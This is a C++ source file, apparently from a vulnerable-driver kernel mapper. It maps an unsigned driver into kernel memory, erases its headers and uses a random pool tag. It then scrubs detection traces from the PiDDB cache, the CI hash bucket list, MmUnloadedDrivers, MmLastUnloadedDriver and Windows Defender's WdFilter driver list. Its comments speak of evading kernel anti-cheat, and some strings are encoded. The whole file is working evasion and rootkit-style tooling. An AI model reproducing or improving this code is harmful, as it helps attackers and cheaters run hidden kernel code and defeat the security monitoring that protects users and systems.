    USHORT CreatorBackTraceIndex;
    USHORT ObjectTypeIndex;
    ULONG HandleAttributes;
    ULONG Reserved;
} TRACE_SYSTEM_HANDLE_ENTRY;

typedef struct _TRACE_SYSTEM_HANDLE_INFORMATION_EX {
    ULONG_PTR HandleCount;
    ULONG_PTR Reserved;
    TRACE_SYSTEM_HANDLE_ENTRY Handles[1];
} TRACE_SYSTEM_HANDLE_INFORMATION_EX;

typedef struct _TRACE_RTL_BALANCED_LINKS {
    struct _TRACE_RTL_BALANCED_LINKS* Parent;
    struct _TRACE_RTL_BALANCED_LINKS* LeftChild;
    struct _TRACE_RTL_BALANCED_LINKS* RightChild;
    CHAR Balance;
    UCHAR Reserved[3];
} TRACE_RTL_BALANCED_LINKS;

typedef struct _TRACE_RTL_AVL_TABLE {
    TRACE_RTL_BALANCED_LINKS BalancedRoot;
    PVOID OrderedPointer;
    ULONG WhichOrderedElement;
    ULONG NumberGenericTableElements;
    ULONG DepthOfTree;
    PVOID RestartKey;
    ULONG DeleteCount;
    PVOID CompareRoutine;
    PVOID AllocateRoutine;
    PVOID FreeRoutine;
    PVOID TableContext;
} TRACE_RTL_AVL_TABLE;

typedef struct _TRACE_PIDDB_CACHE_ENTRY {
    LIST_ENTRY List;
    UNICODE_STRING DriverName;
    ULONG TimeDateStamp;
    NTSTATUS LoadStatus;
    char pad[16];
} TRACE_PIDDB_CACHE_ENTRY;

typedef struct _TRACE_HASH_BUCKET_ENTRY {
    struct _TRACE_HASH_BUCKET_ENTRY* Next;
    UNICODE_STRING DriverName;
    ULONG CertHash[5];
} TRACE_HASH_BUCKET_ENTRY;

struct TraceSectionBlob {
    uint64_t base = 0;
    uint64_t addr = 0;
    std::vector<uint8_t> data;
};

static bool IsKernelAddress(uint64_t a) { return a >= 0xFFFF800000000000ULL; }

static bool LoadKernelSection(const wchar_t* moduleName, const char* sectionName, TraceSectionBlob* out) {
    if (!out) return false;
    out->base = GetModuleBase(moduleName);
    out->addr = 0;
    out->data.clear();
    if (!out->base) return false;
    BYTE hdr[0x1000]{};
    if (!ReadKernel(out->base, hdr, sizeof(hdr))) return false;
    auto* dos = (IMAGE_DOS_HEADER*)hdr;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0) return false;
    uint32_t ntOff = (uint32_t)dos->e_lfanew;
    if (ntOff + sizeof(IMAGE_NT_HEADERS64) > sizeof(hdr)) return false;
    auto* nt = (IMAGE_NT_HEADERS64*)(hdr + ntOff);
    if (nt->Signature != IMAGE_NT_SIGNATURE || nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return false;
    WORD nsec = nt->FileHeader.NumberOfSections;
    if (!nsec || nsec > 96) return false;
    uint64_t shAddr = out->base + ntOff + sizeof(DWORD) + sizeof(IMAGE_FILE_HEADER) + nt->FileHeader.SizeOfOptionalHeader;
    std::vector<IMAGE_SECTION_HEADER> secs(nsec);
    if (!ReadKernel(shAddr, secs.data(), (uint64_t)nsec * sizeof(IMAGE_SECTION_HEADER))) return false;
    for (WORD i = 0; i < nsec; ++i) {
        char nm[9]{};
        memcpy(nm, secs[i].Name, 8);
        if (_stricmp(nm, sectionName) != 0) continue;
        uint32_t size = secs[i].Misc.VirtualSize ? secs[i].Misc.VirtualSize : secs[i].SizeOfRawData;
        if (!secs[i].VirtualAddress || !size || size > 64u * 1024u * 1024u) return false;
        out->addr = out->base + secs[i].VirtualAddress;
        out->data.resize(size);
        if (!ReadKernel(out->addr, out->data.data(), size)) {
            out->data.clear();
            out->addr = 0;
            return false;
        }
        return true;
    }
    return false;
}

static uint64_t FindInBlob(const TraceSectionBlob& sec, const char* pat, const char* mask, int* outCount = nullptr) {
    size_t plen = strlen(mask);
    int count = 0;
    uint64_t first = 0;
    if (!plen || sec.data.size() < plen) {
        if (outCount) *outCount = 0;
        return 0;
    }
    for (size_t i = 0; i + plen <= sec.data.size(); ++i) {
        size_t j = 0;
        for (; j < plen; ++j) {
            if (mask[j] == 'x' && sec.data[i + j] != (uint8_t)pat[j]) break;
        }
        if (j == plen) {
            if (!first) first = sec.addr + i;
            if (++count >= 2) break;
        }
    }
    if (outCount) *outCount = count;
    return first;
}

static uint64_t ResolveRelativeAddress(uint64_t instruction, uint32_t offset, uint32_t instructionSize) {
    int32_t disp = 0;
    if (!instruction || !ReadKernel(instruction + offset, &disp, sizeof(disp))) return 0;
    return (uint64_t)((int64_t)instruction + (int64_t)instructionSize + (int64_t)disp);
}

static void AsciiLowerW(std::wstring& s) {
    for (auto& c : s) {
        if (c >= L'A' && c <= L'Z') c = (wchar_t)(c + 32);
    }
}

static bool KernelExclusiveLock(uint64_t fn, uint64_t lockAddr) {
    if (!fn || !lockAddr) return false;
    uint64_t r = CallKernelFunction(fn, lockAddr, 1, 0, 0);
    return (r & 0xFFu) != 0;
}

static void KernelReleaseLock(uint64_t fn, uint64_t lockAddr) {
    if (fn && lockAddr) CallKernelFunction(fn, lockAddr, 0, 0, 0);
}

static const wchar_t* CleanPiDDBCache(const TraceSectionBlob& ntPage, uint64_t ntBase,
                                      const wchar_t* driverName, uint32_t timestamp) {
    // PiDDBLock and PiDDBCacheTable signatures (kdmapper patterns for 20H2-24H2+).
    const char* lockPat1 = "\x8B\xD8\x85\xC0\x0F\x88\x00\x00\x00\x00\x65\x48\x8B\x04\x25\x00\x00\x00\x00\x66\xFF\x88\x00\x00\x00\x00\xB2\x01\x48\x8D\x0D\x00\x00\x00\x00\xE8\x00\x00\x00\x00\x4C\x8B\x00\x24";
    const char* lockMask1 = "xxxxxx????xxxxx????xxx????xxxxx????x????xx?x";
    const char* lockPat2 = "\x48\x8B\x0D\x00\x00\x00\x00\x48\x85\xC9\x0F\x85\x00\x00\x00\x00\x48\x8D\x0D\x00\x00\x00\x00\xE8\x00\x00\x00\x00\xE8";
    const char* lockMask2 = "xxx????xxxxx????xxx????x????x";
    const char* lockPat3 = "\x8B\xD8\x85\xC0\x0F\x88\x00\x00\x00\x00\x65\x48\x8B\x04\x25\x00\x00\x00\x00\x48\x8D\x0D\x00\x00\x00\x00\xB2\x01\x66\xFF\x88\x00\x00\x00\x00\x90\xE8\x00\x00\x00\x00\x4C\x8B\x00\x24";
    const char* lockMask3 = "xxxxxx????xxxxx????xxx????xxxxx????xx????xx?x";
    const char* tablePat1 = "\x66\x03\xD2\x48\x8D\x0D";
    const char* tableMask1 = "xxxxxx";
    const char* tablePat2 = "\x48\x8B\xF9\x33\xC0\x48\x8D\x0D";
    const char* tableMask2 = "xxxxxxxx";

    uint64_t lockAddr = 0;
    uint64_t hit = FindInBlob(ntPage, lockPat1, lockMask1);
    if (hit) {
        uint64_t p = ResolveRelativeAddress(hit + 28, 3, 7);
        if (IsKernelAddress(p)) lockAddr = p;
    }
    if (!lockAddr) {
        hit = FindInBlob(ntPage, lockPat2, lockMask2);
        if (hit) {
            uint64_t p = ResolveRelativeAddress(hit + 16, 3, 7);
            if (IsKernelAddress(p)) lockAddr = p;
        }
    }
    if (!lockAddr) {
        hit = FindInBlob(ntPage, lockPat3, lockMask3);
        if (hit) {
            uint64_t p = ResolveRelativeAddress(hit + 19, 3, 7);
            if (IsKernelAddress(p)) lockAddr = p;
        }
    }
    uint64_t tableAddr = 0;
    hit = FindInBlob(ntPage, tablePat1, tableMask1);
    if (hit) {
        uint64_t p = ResolveRelativeAddress(hit, 6, 10);
        if (IsKernelAddress(p)) tableAddr = p;
    }
    if (!tableAddr) {
        hit = FindInBlob(ntPage, tablePat2, tableMask2);
        if (hit) {
            uint64_t p = ResolveRelativeAddress(hit, 8, 12);
            if (IsKernelAddress(p)) tableAddr = p;
        }
    }
    if (!lockAddr || !tableAddr) return L"not_found";

    uint64_t acquire = GetKernelExport(ntBase, g_sExAcquire.c_str());
    uint64_t release = GetKernelExport(ntBase, g_sExRelease.c_str());
    uint64_t lookup = GetKernelExport(ntBase, g_sRtlLookup.c_str());
    uint64_t del = GetKernelExport(ntBase, g_sRtlDelete.c_str());
    if (!acquire || !release || !lookup || !del) return L"failed";

    TRACE_PIDDB_CACHE_ENTRY local{};
    size_t nlen = wcslen(driverName);
    local.DriverName.Buffer = (PWSTR)driverName;
    local.DriverName.Length = (USHORT)(nlen * 2);
    local.DriverName.MaximumLength = (USHORT)(nlen * 2 + 2);
    local.TimeDateStamp = timestamp;

    if (!KernelExclusiveLock(acquire, lockAddr)) return L"failed";
    uint64_t found = CallKernelFunction(lookup, tableAddr, (uint64_t)(uintptr_t)&local, 0, 0);
    if (!found) {
        KernelReleaseLock(release, lockAddr);
        return L"not_found";
    }
    uint64_t nextEntry = 0, prevEntry = 0;
    if (ReadKernel(found, &nextEntry, sizeof(nextEntry)) &&
        ReadKernel(found + 8, &prevEntry, sizeof(prevEntry)) &&
        IsKernelAddress(nextEntry) && IsKernelAddress(prevEntry)) {
        WriteKernel(prevEntry, &nextEntry, sizeof(nextEntry));       // prev->Flink
        WriteKernel(nextEntry + 8, &prevEntry, sizeof(prevEntry));   // next->Blink
    }
    bool deleted = CallKernelFunction(del, tableAddr, found, 0, 0) != 0;
    if (deleted) {
        uint32_t delCount = 0;
        uint64_t cntAddr = tableAddr + offsetof(TRACE_RTL_AVL_TABLE, DeleteCount);
        if (ReadKernel(cntAddr, &delCount, sizeof(delCount)) && delCount > 0) {
            delCount--;
            WriteKernel(cntAddr, &delCount, sizeof(delCount));
        }
    }
    KernelReleaseLock(release, lockAddr);
    return deleted ? L"cleaned" : L"failed";
}

static const wchar_t* CleanKernelHashBucket(const wchar_t* driverName) {
    TraceSectionBlob ci;
    if (!LoadKernelSection(g_ciName.c_str(), "PAGE", &ci)) return L"not_found";
    const char* sigPat = "\x48\x8B\x1D\x00\x00\x00\x00\xEB\x00\xF7\x43\x40\x00\x20\x00\x00";
    const char* sigMask = "xxx????x?xxxxxxx";
    uint64_t sig = FindInBlob(ci, sigPat, sigMask);
    if (!sig) return L"not_found";

    uint64_t lockInstr = 0;
    if (sig > ci.addr) {
        uint64_t start = (sig - ci.addr) > 50 ? sig - 50 : ci.addr;
        size_t off = (size_t)(start - ci.addr);
        size_t end = (size_t)(sig - ci.addr);
        if (end > ci.data.size()) end = ci.data.size();
        for (size_t i = off; i + 3 <= end; ++i) {
            if (ci.data[i] == 0x48 && ci.data[i + 1] == 0x8D && ci.data[i + 2] == 0x0D) {
                lockInstr = ci.addr + i;
                break;
            }
        }
    }
    if (!lockInstr) return L"not_found";

    uint64_t listAddr = ResolveRelativeAddress(sig, 3, 7);
    uint64_t lockAddr = ResolveRelativeAddress(lockInstr, 3, 7);
    if (!IsKernelAddress(listAddr) || !IsKernelAddress(lockAddr)) return L"failed";

    uint64_t ntBase = GetModuleBase(g_ntosName.c_str());
    uint64_t acquire = GetKernelExport(ntBase, g_sExAcquire.c_str());
    uint64_t release = GetKernelExport(ntBase, g_sExRelease.c_str());
    uint64_t freePool = GetKernelExport(ntBase, g_sExFreePool.c_str());
    if (!acquire || !release || !freePool) return L"failed";
    if (!KernelExclusiveLock(acquire, lockAddr)) return L"failed";

    uint64_t first = 0;
    if (!ReadKernel(listAddr, &first, sizeof(first))) {
        KernelReleaseLock(release, lockAddr);
        return L"failed";
    }
    if (!first) {
        KernelReleaseLock(release, lockAddr);
        return L"not_found";
    }
    std::wstring lname = driverName;
    AsciiLowerW(lname);
    uint64_t prevLinkAddr = listAddr;
    uint64_t entry = first;
    bool cleaned = false;
    for (int iter = 0; iter < 4096 && IsKernelAddress(entry); ++iter) {
        uint64_t next = 0;
        if (!ReadKernel(entry, &next, sizeof(next))) break;
        UNICODE_STRING us{};
        if (ReadKernel(entry + offsetof(TRACE_HASH_BUCKET_ENTRY, DriverName), &us, sizeof(us)) &&
            us.Length > 0 && us.Length < 1024 && IsKernelAddress((uint64_t)us.Buffer)) {
            std::vector<wchar_t> wbuf((size_t)us.Length / 2 + 1, 0);
            if (ReadKernel((uint64_t)us.Buffer, wbuf.data(), us.Length)) {
                wbuf[us.Length / 2] = 0;
                std::wstring s(wbuf.data());
                AsciiLowerW(s);
                if (s.find(lname) != std::wstring::npos) {
                    if (WriteKernel(prevLinkAddr, &next, sizeof(next))) {
                        CallKernelFunction(freePool, entry, 0, 0, 0);
                        cleaned = true;
                    }
                    break;
                }
            }
        }
        prevLinkAddr = entry;
        entry = next;
    }
    KernelReleaseLock(release, lockAddr);
    return cleaned ? L"cleaned" : L"not_found";
}

static const wchar_t* CleanUnloadedDriverTrace() {
    if (g_vulnDevice == INVALID_HANDLE_VALUE || !g_vulnDevice || !g_NtQuerySystemInformation) return L"failed";
    ULONG len = 0;
    g_NtQuerySystemInformation(64 /*SystemExtendedHandleInformation*/, nullptr, 0, &len);
    if (!len) return L"failed";
    std::vector<BYTE> buf;
    NTSTATUS st = (NTSTATUS)0xC0000004L;
    for (int attempt = 0; attempt < 8; ++attempt) {
        buf.resize((size_t)len + 0x1000);
        ULONG ret = 0;
        st = g_NtQuerySystemInformation(64, buf.data(), (ULONG)buf.size(), &ret);
        if (st == 0) break;
        if ((uint32_t)st != 0xC0000004u) break;
        len = ret > buf.size() ? ret : (ULONG)(buf.size() * 2);
        if (len > 64u * 1024u * 1024u) return L"failed";
    }
    if (st != 0) return L"failed";
    auto* info = (TRACE_SYSTEM_HANDLE_INFORMATION_EX*)buf.data();
    uint64_t object = 0;
    uintptr_t pid = (uintptr_t)GetCurrentProcessId();
    for (ULONG_PTR i = 0; i < info->HandleCount; ++i) {
        if ((uintptr_t)info->Handles[i].UniqueProcessId != pid) continue;
        if (info->Handles[i].HandleValue == g_vulnDevice) {
            object = (uint64_t)(uintptr_t)info->Handles[i].Object;
            break;
        }
    }
    if (!object) return L"failed";
    uint64_t deviceObject = 0, driverObject = 0, driverSection = 0;
    if (!ReadKernel(object + 8, &deviceObject, sizeof(deviceObject)) || !deviceObject) return L"failed";
    if (!ReadKernel(deviceObject + 8, &driverObject, sizeof(driverObject)) || !driverObject) return L"failed";
    if (!ReadKernel(driverObject + 0x28, &driverSection, sizeof(driverSection)) || !driverSection) return L"failed";
    // KLDR_DATA_TABLE_ENTRY: FullDllName at +0x48, BaseDllName at +0x58.
    // MiRememberUnloadedDriver skips the MmUnloadedDrivers entry when
    // BaseDllName.Length == 0; clearing FullDllName too removes the remaining
    // PsLoadedModuleList name copy, and scrubbing both buffers removes the
    // pool-resident strings before NtUnloadDriver. MmLastUnloadedDriver stays
    // unchanged/consistent because no entry is appended.
    UNICODE_STRING baseName{}, fullName{};
    if (!ReadKernel(driverSection + 0x58, &baseName, sizeof(baseName))) return L"failed";
    if (!ReadKernel(driverSection + 0x48, &fullName, sizeof(fullName))) return L"failed";
    if (baseName.Length == 0 && fullName.Length == 0) return L"cleaned";
    auto nameMatches = [&](const UNICODE_STRING& us) -> bool {
        if (us.Length == 0 || us.Length >= 512 || !IsKernelAddress((uint64_t)us.Buffer)) return false;
        std::vector<wchar_t> wbuf((size_t)us.Length / 2 + 1, 0);
        if (!ReadKernel((uint64_t)us.Buffer, wbuf.data(), us.Length)) return false;
        wbuf[us.Length / 2] = 0;
        std::wstring s(wbuf.data());
        return s.find(g_vulnServiceName) != std::wstring::npos;
    };
    bool match = nameMatches(baseName) || nameMatches(fullName);
    if (!match) return L"failed";
    auto scrubName = [&](ULONG offset, const UNICODE_STRING& us) -> bool {
        if (us.Length > 0 && us.Length < 1024 && IsKernelAddress((uint64_t)us.Buffer)) {
            std::vector<uint8_t> zeros((size_t)us.Length, 0);
            if (!WriteKernel((uint64_t)us.Buffer, zeros.data(), zeros.size())) return false;
        }
        UNICODE_STRING cleared = us;
        cleared.Length = 0;
        cleared.MaximumLength = 0;
        return WriteKernel(driverSection + offset, &cleared, sizeof(cleared));
    };
    if (!scrubName(0x48, fullName) || !scrubName(0x58, baseName)) return L"failed";
    return L"cleaned";
}

// Best-effort MmLastUnloadedDriver cleanup. On images where the kernel exports
// this data symbol (or a compatible alias) clear the cached last-unloaded
// driver pointer; otherwise report skipped. This does not hide driver-load
// ETW/CI telemetry (which remains visible to kernel anti-cheat).
static const wchar_t* CleanLastUnloadedDriver() {
    uint64_t ntBase = GetModuleBase(g_ntosName.c_str());
    if (!ntBase) return L"failed";
    uint64_t varAddr = GetKernelExport(ntBase, "MmLastUnloadedDriver");
    if (!varAddr) return L"skipped";
    uint64_t zero = 0;
    if (!WriteKernel(varAddr, &zero, sizeof(zero))) return L"failed";
    uint64_t verify = 1;
    if (!ReadKernel(varAddr, &verify, sizeof(verify))) return L"failed";
    return verify == 0 ? L"cleaned" : L"failed";
}

static const wchar_t* CleanWdFilterDriverList(const wchar_t* driverName) {
    uint64_t wdfSize = 0;
    uint64_t wdfBase = GetModuleInfo(g_wdFilterName.c_str(), &wdfSize);
    if (!wdfBase || !wdfSize) return L"skipped";
    TraceSectionBlob wd;
    if (!LoadKernelSection(g_wdFilterName.c_str(), "PAGE", &wd)) return L"not_found";

    const char* listPat = "\x48\x8B\x0D\x00\x00\x00\x00\xFF\x05";
    const char* listMask = "xxx????xx";
    const char* countPat = "\xFF\x05\x00\x00\x00\x00\x48\x39\x11";
    const char* countMask = "xx????xxx";
    const char* freePat1 = "\x89\x00\x08\xE8\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xE9";
    const char* freeMask1 = "x?xx???????????x";
    const char* freePat2 = "\x89\x00\x08\x00\x00\x00\xE8\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xE9";
    const char* freeMask2 = "x?x???x???????????x";

    uint64_t listSig = FindInBlob(wd, listPat, listMask);
    uint64_t countSig = FindInBlob(wd, countPat, countMask);
    if (!listSig || !countSig) return L"not_found";
    uint64_t freeInstr = 0;
    uint64_t freeSig = FindInBlob(wd, freePat1, freeMask1);
    if (freeSig) freeInstr = freeSig + 3;
    else {
        freeSig = FindInBlob(wd, freePat2, freeMask2);
        if (freeSig) freeInstr = freeSig + 6;
    }
    if (!freeInstr) return L"not_found";

    uint64_t listHead = ResolveRelativeAddress(listSig, 3, 7) - 8;
    uint64_t countAddr = ResolveRelativeAddress(countSig, 2, 6);
    uint64_t arrayAddr = 0;
    if (!ReadKernel(countAddr + 8, &arrayAddr, sizeof(arrayAddr)) || !IsKernelAddress(arrayAddr)) return L"failed";
    uint64_t freeFn = ResolveRelativeAddress(freeInstr, 1, 5);
    auto inModule = [&](uint64_t a) { return a >= wdfBase && a < wdfBase + wdfSize; };
    if (!inModule(listHead) || !inModule(countAddr) || !inModule(freeFn)) return L"failed";

    std::wstring lname = driverName;
    AsciiLowerW(lname);
    uint64_t entry = 0;
    if (!ReadKernel(listHead, &entry, sizeof(entry))) return L"failed";
    for (int iter = 0; iter < 1024 && IsKernelAddress(entry) && entry != listHead; ++iter) {
        uint64_t nextLink = 0;
        if (!ReadKernel(entry, &nextLink, sizeof(nextLink))) break;
        UNICODE_STRING us{};
        if (ReadKernel(entry + 0x10, &us, sizeof(us)) &&
            us.Length > 0 && us.Length < 1024 && IsKernelAddress((uint64_t)us.Buffer)) {
            std::vector<wchar_t> wbuf((size_t)us.Length / 2 + 1, 0);
            if (ReadKernel((uint64_t)us.Buffer, wbuf.data(), us.Length)) {
                wbuf[us.Length / 2] = 0;
                std::wstring s(wbuf.data());
                AsciiLowerW(s);
                if (s.find(lname) != std::wstring::npos) {
                    uint64_t sameIndexList = entry - 0x10;
                    bool removedArray = false;
                    for (int k = 0; k < 256; ++k) {
                        uint64_t val = 0;
                        if (!ReadKernel(arrayAddr + (uint64_t)k * 8, &val, sizeof(val))) break;
                        if (val == sameIndexList) {
                            uint64_t sentinel = countAddr + 1;
                            if (WriteKernel(arrayAddr + (uint64_t)k * 8, &sentinel, sizeof(sentinel))) removedArray = true;
                            break;
                        }
                    }
                    if (!removedArray) return L"failed";
                    uint64_t nextEntry = 0, prevEntry = 0;
                    if (!ReadKernel(entry, &nextEntry, sizeof(nextEntry)) ||
                        !ReadKernel(entry + 8, &prevEntry, sizeof(prevEntry))) return L"failed";
                    if (IsKernelAddress(nextEntry) && IsKernelAddress(prevEntry)) {
                        WriteKernel(nextEntry + 8, &prevEntry, sizeof(prevEntry));
                        WriteKernel(prevEntry, &nextEntry, sizeof(nextEntry));
                    }
                    ULONG count = 0;
                    if (ReadKernel(countAddr, &count, sizeof(count)) && count > 0) {
                        count--;
                        WriteKernel(countAddr, &count, sizeof(count));
                    }
                    uint64_t driverInfo = entry - 0x20;
                    USHORT magic = 0;
                    if (ReadKernel(driverInfo, &magic, sizeof(magic)) && magic == 0xDA18) {
                        CallKernelFunction(freeFn, driverInfo, 0, 0, 0);
                    }
                    return L"cleaned";
                }
            }
        }
        entry = nextLink;
    }
    return L"not_found";
}

static void CleanDriverTraces(const std::vector<uint8_t>& raw) {
    const wchar_t* piddb = L"skipped";
    const wchar_t* hash = L"skipped";
    const wchar_t* unloaded = L"skipped";
    const wchar_t* wdf = L"skipped";
    uint32_t timestamp = 0;
    if (raw.size() >= sizeof(IMAGE_DOS_HEADER)) {
        auto* dos = (const IMAGE_DOS_HEADER*)raw.data();
        if (dos->e_magic == IMAGE_DOS_SIGNATURE && dos->e_lfanew > 0) {
            uint32_t off = (uint32_t)dos->e_lfanew;
            if ((size_t)off + sizeof(IMAGE_NT_HEADERS64) <= raw.size()) {
                auto* nt = (const IMAGE_NT_HEADERS64*)(raw.data() + off);
                if (nt->Signature == IMAGE_NT_SIGNATURE) timestamp = nt->FileHeader.TimeDateStamp;
            }
        }
    }
    uint64_t ntBase = GetModuleBase(g_ntosName.c_str());
    TraceSectionBlob ntPage;
    if (ntBase && LoadKernelSection(g_ntosName.c_str(), "PAGE", &ntPage)) {
        piddb = CleanPiDDBCache(ntPage, ntBase, g_vulnServiceName.c_str(), timestamp);
    } else {
        piddb = L"failed";
    }
    hash = CleanKernelHashBucket(g_vulnServiceName.c_str());
    unloaded = CleanUnloadedDriverTrace();
    wdf = CleanWdFilterDriverList(g_vulnServiceName.c_str());
    const wchar_t* lastUnloaded = CleanLastUnloadedDriver();
    std::wstring fmt = WDec(kEncTraceFmt, sizeof(kEncTraceFmt));
    wprintf(fmt.c_str(), piddb, hash, unloaded, wdf);
    // Supplemental: report MmLastUnloadedDriver cleanup result separately; failed
    // cleanup attempts stay visible as failures (no fake success).
    wprintf(L"trace_last_unloaded=%ls\n", lastUnloaded);
}

static bool MapFilterDriver(const std::vector<uint8_t>& raw, std::wstring* err, uint64_t* outBase) {
    if (raw.size() < sizeof(IMAGE_DOS_HEADER)) {
        *err = L"empty image";
        return false;
    }
    auto* dos = (IMAGE_DOS_HEADER*)raw.data();
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0 ||
        (size_t)dos->e_lfanew + sizeof(IMAGE_NT_HEADERS64) > raw.size()) {
        *err = L"invalid image header";
        return false;
    }
    auto* nt = (IMAGE_NT_HEADERS64*)(raw.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE || nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        *err = L"image is not PE32+";
        return false;
    }
    uint32_t imageSize = nt->OptionalHeader.SizeOfImage;
    uint32_t headerSize = nt->OptionalHeader.SizeOfHeaders;
    if (!imageSize || imageSize > 16 * 1024 * 1024 || headerSize > raw.size()) {
        *err = L"invalid image size";
        return false;
    }
    std::vector<uint8_t> img(imageSize, 0);
    memcpy(img.data(), raw.data(), headerSize);
    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i) {
        uint32_t va = sec[i].VirtualAddress;
        uint32_t rawSize = sec[i].SizeOfRawData;
        uint32_t rawOff = sec[i].PointerToRawData;
        uint32_t copyLen = rawSize;
        if (sec[i].Misc.VirtualSize && copyLen > sec[i].Misc.VirtualSize) copyLen = sec[i].Misc.VirtualSize;
        if (copyLen && va < imageSize && rawOff < raw.size()) {
            if (copyLen > imageSize - va) copyLen = imageSize - va;
            if (rawOff + copyLen > raw.size()) copyLen = (uint32_t)(raw.size() - rawOff);
            memcpy(img.data() + va, raw.data() + rawOff, copyLen);
        }
    }

    uint64_t ntBase = GetModuleBase(g_ntosName.c_str());
    uint64_t allocFn = GetKernelExport(ntBase, g_sExAllocPoolWithTag.c_str());
    uint64_t freeFn = GetKernelExport(ntBase, g_sExFreePoolWithTag.c_str());
    uint64_t createDrvFn = GetKernelExport(ntBase, g_sIoCreateDriver.c_str());
    if (!ntBase || !allocFn || !createDrvFn) {
        *err = L"failed to resolve ntoskrnl mapping exports";
        return false;
    }

    // Resolve imports in the local copy.
    DWORD impRva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress;
    DWORD impSize = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].Size;
    if (impRva && impSize) {
        if (impRva >= imageSize || impSize > imageSize - impRva) { *err = L"bad import directory"; return false; }
        auto* desc = (IMAGE_IMPORT_DESCRIPTOR*)(img.data() + impRva);
        for (; desc->Name; ++desc) {
            if (desc->Name >= imageSize) { *err = L"bad import module name"; return false; }
            const char* modName = (const char*)(img.data() + desc->Name);
            uint64_t modBase = ntBase;
            if (_stricmp(modName, "ntoskrnl.exe") != 0 && _stricmp(modName, "ntoskrnl") != 0) {
                // Only ntoskrnl imports are expected for this WDM driver.
                *err = L"unexpected import module";
                return false;
            }
            DWORD thunkRva = desc->OriginalFirstThunk ? desc->OriginalFirstThunk : desc->FirstThunk;
            if (thunkRva >= imageSize) { *err = L"bad thunk directory"; return false; }
            auto* thunk = (IMAGE_THUNK_DATA64*)(img.data() + thunkRva);
            auto* iat = (IMAGE_THUNK_DATA64*)(img.data() + desc->FirstThunk);
            for (; thunk->u1.AddressOfData; ++thunk, ++iat) {
                if (thunk->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                    *err = L"ordinal import unsupported";
                    return false;
                }
                DWORD nameRva = (DWORD)thunk->u1.AddressOfData;
                if (nameRva + 2 >= imageSize) { *err = L"bad import name RVA"; return false; }
                const char* fnName = (const char*)(img.data() + nameRva + 2);
                uint64_t fn = GetKernelExport(modBase, fnName);
                if (!fn) {
                    wchar_t buf[256];
                    swprintf(buf, 256, L"unresolved import: %hs", fnName);
                    *err = buf;
                    return false;
                }
                iat->u1.Function = fn;
            }
        }
    }

    LARGE_INTEGER qpc{};
    QueryPerformanceCounter(&qpc);
    uint64_t seedRandom = (uint64_t)qpc.QuadPart ^ ((uint64_t)GetCurrentProcessId() << 32) ^ (uint64_t)GetTickCount64();
    seedRandom ^= seedRandom << 13; seedRandom ^= seedRandom >> 7; seedRandom ^= seedRandom << 17;
    uint32_t poolTag = (uint32_t)(seedRandom & 0xFFFFFFFFu);
    if (!poolTag) poolTag = 0x4B6D7A31u;
    uint64_t poolBase = CallKernelFunction(allocFn, 0 /*NonPagedPool*/, imageSize, poolTag, 0);
    if (!poolBase || poolBase < 0xFFFF000000000000ULL) {
        *err = L"no executable pool";
        return false;
    }

    // Relocations.
    DWORD relRva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress;
    DWORD relSize = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size;
    if (relRva && relSize) {
        if (relRva >= imageSize || relSize > imageSize - relRva) { *err = L"bad relocation directory"; return false; }
        uint64_t delta = poolBase - nt->OptionalHeader.ImageBase;
        BYTE* p = img.data() + relRva;
        BYTE* end = p + relSize;
        while (p + sizeof(IMAGE_BASE_RELOCATION) <= end) {
            auto* blk = (IMAGE_BASE_RELOCATION*)p;
            if (!blk->SizeOfBlock || p + blk->SizeOfBlock > end) break;
            DWORD count = (blk->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
            auto* items = (WORD*)(blk + 1);
            for (DWORD i = 0; i < count; ++i) {
                WORD type = items[i] >> 12;
                WORD off = items[i] & 0x0FFF;
                if (type == IMAGE_REL_BASED_DIR64) {
                    size_t at = (size_t)blk->VirtualAddress + off;
                    if (at + sizeof(uint64_t) > imageSize) { *err = L"bad relocation offset"; return false; }
                    *(uint64_t*)(img.data() + at) += delta;
                }
            }
            p += blk->SizeOfBlock;
        }
    }

    if (!WriteKernel(poolBase, img.data(), imageSize)) {
        if (freeFn) CallKernelFunction(freeFn, poolBase, 0, 0, 0);
        *err = L"failed to write image";
        return false;
    }
    uint64_t entry = poolBase + nt->OptionalHeader.AddressOfEntryPoint;
    LogLine(L"");
    uint64_t status = CallKernelFunction(createDrvFn, 0, entry, 0, 0);
    if ((uint32_t)status != 0) {
        if (freeFn) CallKernelFunction(freeFn, poolBase, 0, 0, 0);
        wchar_t buf[128];
        swprintf(buf, 128, L"init routine failed status=0x%08X", (uint32_t)status);
        *err = buf;
        return false;
    }
    if (headerSize && headerSize < imageSize) {
        std::vector<uint8_t> zeros(headerSize, 0);
        WriteKernel(poolBase, zeros.data(), headerSize);
    }
    *outBase = poolBase;
    return true;
}

// Shared seed contract (v4.5.20): 1..63 printable ASCII wide chars, no
// control/newline/NUL. Invalid/missing seeds fail closed (no filter load).
static bool IsValidSeedW(const std::wstring& seed) {
    if (seed.empty() || seed.size() > 63) return false;
    for (wchar_t c : seed) {
        if (c < 0x20 || c > 0x7E) return false;
    }
    return true;
}

static std::wstring DeriveCtlName(const std::wstring& seed) {
    static const wchar_t kHex[] = L"0123456789abcdef";
    uint64_t h = 1469598103934665603ULL;
    for (char ch : g_sKwctl) {
        h ^= (uint8_t)ch;
        h *= 1099511628211ULL;
    }
    for (wchar_t c : seed) {
        h ^= (uint8_t)(c & 0x7F);
        h *= 1099511628211ULL;
    }
    std::wstring out;
    out.reserve(16);
